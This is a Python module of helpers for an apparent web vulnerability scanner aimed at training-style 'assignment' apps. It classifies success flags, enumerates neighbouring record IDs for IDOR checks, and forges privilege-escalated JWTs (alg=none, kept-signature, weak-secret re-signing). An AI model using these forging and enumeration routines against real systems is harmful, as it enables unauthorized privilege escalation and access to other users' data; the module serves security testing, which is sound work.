"""Assignment-form proof helpers (pure functions).

Stateful assignment/training APIs answer form submissions with a
structured success boolean (``completed``/``success``/``solved``/...)
plus feedback/output text, and often only work after the content page
carrying the form was opened in the same session. A success flip that
fires for an exploit payload but not for benign/false-condition
controls, combined with class evidence (SQL error text, unencoded
reflection, another identity's record), is machine-checkable proof.

These helpers only classify response bodies and package proof; the
scanner owns dispatch.
"""
from __future__ import annotations

import hashlib
import json
import re
from datetime import datetime, timezone
from typing import Any, Dict, Optional

_SUCCESS_KEYS = ("lessoncompleted", "completed", "success", "solved",
                 "correct", "passed", "assignmentcompleted", "iscomplete")


def parse_json_body(body: str) -> Optional[Dict[str, Any]]:
    text = (body or "").lstrip()
    if text.startswith(")]}'"):
        text = text[4:].lstrip()
    if not text.startswith("{"):
        return None
    try:
        data = json.loads(text)
    except ValueError:
        return None
    return data if isinstance(data, dict) else None


def success_state(body: str) -> Optional[bool]:
    """Structured success boolean from an assignment-shaped JSON body.

    Returns True/False when a recognized success field is present,
    None when the body carries no such oracle.
    """
    data = parse_json_body(body)
    if data is None:
        return None
    lowered = {str(k).lower().replace("_", ""): v
               for k, v in data.items()}
    for key in _SUCCESS_KEYS:
        value = lowered.get(key)
        if isinstance(value, bool):
            return value
    return None


def identity_fields(body: str) -> Dict[str, Any]:
    """Identity-ish fields from a JSON record (own/other comparison).

    Assignment wrappers nest the record in an ``output`` string; look
    one level in when the top level has no identity fields.
    """
    data = parse_json_body(body)
    if data is None:
        return _kv_map_fields(body or "")
    keys = ("userid", "user_id", "id", "username", "name", "email",
            "role", "accountid", "account_id")
    lowered = {str(k).lower(): v for k, v in data.items()}
    found = {k: lowered[k] for k in keys if k in lowered}
    if found:
        return found
    for value in data.values():
        if isinstance(value, str) and value.lstrip().startswith("{"):
            nested = identity_fields(value)
            if nested:
                return nested
        if isinstance(value, dict):
            vl = {str(k).lower(): v for k, v in value.items()}
            nested = {k: vl[k] for k in keys if k in vl}
            if nested:
                return nested
    return {}


def quote_snippet(body: str, quote: str, width: int = 400) -> str:
    idx = (body or "").find(quote)
    if idx < 0:
        return (body or "")[:width]
    start = max(0, idx - 120)
    return body[start:idx + len(quote) + width]


def build_proof(*, method: str, url: str, page_url: str, payload: str,
                status: int, body: str, evidence_quote: str,
                delta: str, controls: Dict[str, Any]) -> Dict[str, Any]:
    return {
        "validator": "assignment_proof",
        "verified_at": datetime.now(timezone.utc).isoformat(),
        "request": {"method": method, "url": url, "payload": payload,
                    "primed_page": page_url, "authenticated": True},
        "response": {
            "status": status,
            "body_hash": hashlib.sha256(
                body.encode("utf-8", "ignore")).hexdigest(),
            "body_snippet": quote_snippet(body, evidence_quote),
            "content_length": len(body),
        },
        "observed_delta": delta,
        "evidence_quote": evidence_quote,
        "controls": controls,
    }


_ID_PARAM_RE = re.compile(
    r"(?:^|_)(?:id|userid|user_id|account|accountid|customer|member|"
    r"order|profile)(?:_|$)|(?:user|account|customer|member)id$",
    re.IGNORECASE)


def is_id_param(name: str) -> bool:
    return bool(_ID_PARAM_RE.search(name or ""))


# ---------------------------------------------------------------------------
# Cross-identity / sparse-neighbour IDOR helpers
# ---------------------------------------------------------------------------

_KV_MAP_RE = re.compile(r"\{([^{}]*=[^{}]*)\}")


def _kv_map_fields(text: str) -> Dict[str, Any]:
    """Identity fields from a ``{role=3, name=X, userId=42}`` record.

    Stateful assignment APIs often nest the record as a language-level
    map string inside ``output`` instead of JSON; that is still the
    other identity's record and must parse as evidence.
    """
    keys = ("userid", "user_id", "id", "username", "name", "email",
            "role", "accountid", "account_id")
    for match in _KV_MAP_RE.finditer(text or ""):
        found: Dict[str, Any] = {}
        for pair in match.group(1).split(","):
            if "=" not in pair:
                continue
            key, value = pair.split("=", 1)
            key = key.strip().lower()
            if key in keys:
                found[key] = value.strip().strip("'\"")
        if found:
            return found
    return {}


def neighbour_ids(own_id: str, radius: int = 16) -> list:
    """Bounded interleaved neighbour sweep around a numeric own id.

    Other records are rarely at exactly +1: seeded/training data and
    real tables both leave gaps, so probe +d/-d pairs out to a small
    radius (32 requests worst case, stop on first proof).
    """
    if not str(own_id).isdigit():
        return []
    base = int(own_id)
    out = []
    for d in range(1, radius + 1):
        out.append(str(base + d))
        if base - d > 0:
            out.append(str(base - d))
    return out


# ---------------------------------------------------------------------------
# Assignment-form JWT tampering helpers
# ---------------------------------------------------------------------------

_JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{2,}\."
                     r"[A-Za-z0-9_-]*\b")
_ISSUER_HINT_RE = re.compile(
    r"(?:^|/)(?:login|token|auth|session|signin|sign-in)(?:[/_?]|$)",
    re.IGNORECASE)
_QUOTED_PATH_RE = re.compile(r"""['"]([A-Za-z0-9_./\-]+(?:\?[A-Za-z0-9_=&\-]*)?)['"]""")


def find_jwts(text: str) -> list:
    seen: Dict[str, None] = {}
    for tok in _JWT_RE.findall(text or ""):
        seen.setdefault(tok, None)
    return list(seen)


def issuer_candidates(page_body: str, page_url: str) -> list:
    """Token-issuer URLs quoted in page JS/HTML, resolved vs the page.

    Assignment pages commonly wire a sibling ``.../login?user=`` or
    ``.../gettoken`` call in inline JS; the issuer sets the token
    cookie (or returns the token) that the assignment form then
    consumes. Only same-page relative paths with an auth-ish segment
    qualify, bounded to four.
    """
    from urllib.parse import urljoin, urlparse

    out: Dict[str, None] = {}
    # Quoted JS paths plus unquoted paths in page text/solutions
    # (``GET http://host/app/vote/login?user=Tom``).
    raws = _QUOTED_PATH_RE.findall(page_body or "")
    raws += re.findall(
        r"(?:https?://[^/\s\"'<>]+)?((?:/[A-Za-z0-9_.\-]+)+"
        r"/(?:login|token|auth|session|signin|sign-in)"
        r"(?:\?[A-Za-z0-9_]+=[A-Za-z0-9_.\-]*)?)",
        page_body or "", re.IGNORECASE)
    for raw in raws:
        if not _ISSUER_HINT_RE.search(raw):
            continue
        if raw.endswith((".js", ".css", ".png", ".html")):
            continue
        url = urljoin(page_url, raw)
        if urlparse(url).netloc != urlparse(page_url).netloc:
            continue
        out.setdefault(url, None)
        if len(out) >= 4:
            break
    return list(out)


def page_forms(page_body: str, page_url: str) -> list:
    """(method, action_url, field_names) for forms in a content page.

    Catalog target collection drops no-field forms (nothing to fuzz),
    but a no-field assignment form can still be the JWT consumer:
    the token rides in a cookie, not a field.
    """
    from urllib.parse import urljoin

    forms = []
    for match in re.finditer(
            r"<form\b([^>]*)>(.*?)</form>", page_body or "",
            re.IGNORECASE | re.DOTALL):
        attrs, inner = match.group(1), match.group(2)
        action_m = re.search(r'action\s*=\s*["\']([^"\']*)["\']', attrs,
                             re.IGNORECASE)
        method_m = re.search(r'method\s*=\s*["\']?(\w+)', attrs,
                             re.IGNORECASE)
        action = urljoin(page_url, action_m.group(1)) if action_m \
            else page_url
        fields = re.findall(r'<input[^>]*\bname\s*=\s*["\']([^"\']+)',
                            inner, re.IGNORECASE)
        forms.append(((method_m.group(1).upper() if method_m else "GET"),
                      action, fields))
    return forms


def flip_privilege_claims(claims: Dict[str, Any]):
    """(new_claims, changed_keys): raise privilege-shaped claims.

    Preserves value types (``"false"`` -> ``"true"``, ``False`` ->
    ``True``) because strict claim parsers compare as strings.
    """
    new = dict(claims)
    changed = []
    for key, value in claims.items():
        lk = str(key).lower()
        if lk in ("admin", "is_admin", "isadmin", "is_superuser",
                  "superuser", "staff", "is_staff"):
            if value is True or str(value).lower() == "true":
                continue
            new[key] = "true" if isinstance(value, str) else True
            changed.append(key)
        elif lk in ("role", "roles", "authorities", "scope", "scopes",
                    "permissions", "groups"):
            if isinstance(value, list):
                if not any("admin" in str(v).lower() for v in value):
                    new[key] = list(value) + ["ROLE_ADMIN"]
                    changed.append(key)
            elif isinstance(value, str) and "admin" not in value.lower():
                new[key] = "admin"
                changed.append(key)
    if not changed:
        # No privilege claim present: add the canonical one; a server
        # that never verifies signatures may still honour it.
        new["admin"] = True
        changed.append("admin")
    return new, changed


def jwt_variants(token: str, context=()):
    """(controls, forged) token variants for differential proof.

    Controls: original token, garbage-signature twin. Forged:
    privilege-flipped claims under alg=none, flipped claims keeping
    the original signature, and -- when the HMAC secret is in the
    bounded offline dictionary -- flipped claims correctly re-signed.
    Each entry is (label, token).
    """
    import base64 as _b64
    import hashlib as _hl
    import hmac as _hmac

    from .scanners.jwt import decode_jwt, weak_secret_match

    decoded = decode_jwt(token)
    if not decoded:
        return [], []
    header, claims, sig = decoded

    def enc(obj) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        return _b64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    flipped, _changed = flip_privilege_claims(claims)
    head, payload, _s = token.split(".")
    garbage = f"{head}.{payload}." + _b64.urlsafe_b64encode(
        b"invalid-signature-bytes-000000").rstrip(b"=").decode()
    controls = [("original", token), ("garbage_signature", garbage)]
    forged = [
        ("alg_none_privilege_flip",
         f"{enc({'alg': 'none', 'typ': 'JWT'})}.{enc(flipped)}."),
        ("privilege_flip_kept_signature",
         f"{head}.{enc(flipped)}.{sig}"),
    ]
    secret = weak_secret_match(token, header, claims, context=context)
    if secret:
        alg = str(header.get("alg") or "HS256").upper()
        digest = {"HS256": _hl.sha256, "HS384": _hl.sha384,
                  "HS512": _hl.sha512}.get(alg, _hl.sha256)
        signing = f"{head}.{enc(flipped)}"
        mac = _hmac.new(secret.encode(), signing.encode(), digest)
        resigned = signing + "." + _b64.urlsafe_b64encode(
            mac.digest()).rstrip(b"=").decode()
        forged.append(("weak_secret_resigned_privilege_flip", resigned))
    return controls, forged
